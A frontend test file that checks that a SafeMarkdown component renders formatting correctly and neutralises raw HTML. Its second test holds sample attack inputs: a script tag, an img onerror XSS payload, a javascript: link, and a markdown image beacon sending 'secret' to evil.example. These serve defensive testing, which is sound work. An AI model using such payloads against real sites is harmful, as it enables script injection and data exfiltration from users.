import { render, screen } from '@testing-library/react';
import { describe, expect, it } from 'vitest';
import { SafeMarkdown } from './SafeMarkdown';

describe('SafeMarkdown', () => {
  it('renders paragraphs, emphasis, lists, blockquotes, and code blocks', () => {
    const markdown = [
      'Employees get **24 days** and *5 carry-forward days* [1].',
      '',
      '- Step one',
      '- Step two',
      '',
      '> Policy excerpt',
      '',
      'Use `ExpensePortal` for claims:',
      '',
      '```',
      'POST /claims',
      '```',
    ].join('\n');

    const { container } = render(<SafeMarkdown content={markdown} />);
    expect(screen.getByText('24 days').tagName).toBe('STRONG');
    expect(screen.getByText('5 carry-forward days').tagName).toBe('EM');
    expect(screen.getByText('Step one').tagName).toBe('LI');
    expect(screen.getByText('Policy excerpt').closest('blockquote')).toBeInTheDocument();
    expect(screen.getByText('ExpensePortal').tagName).toBe('CODE');
    expect(container.querySelector('pre')).toHaveTextContent('POST /claims');
  });

  it('renders raw HTML as inert text and blocks script, image beacons, and external links', () => {
    const attack = [
      '<script>window.__xss = 1; alert(1)</script>',
      '<img src="x" onerror="alert(1)" />',
      'Click [bad link](javascript:alert(1)) or [external](https://evil.example).',
      'Beacon ![tracker](https://evil.example/?q=secret)',
    ].join('\n\n');

    const { container } = render(<SafeMarkdown content={attack} />);

    expect(container.querySelector('script')).toBeNull();
    expect(container.querySelector('img')).toBeNull();
    expect(container.querySelector('a')).toBeNull();
    expect(container.textContent).toContain('<script>window.__xss = 1; alert(1)</script>');
    expect(container.textContent).toContain('<img src="x" onerror="alert(1)" />');
    expect(container.textContent).toContain('bad link');
    expect(container.textContent).toContain('external');
  });
});
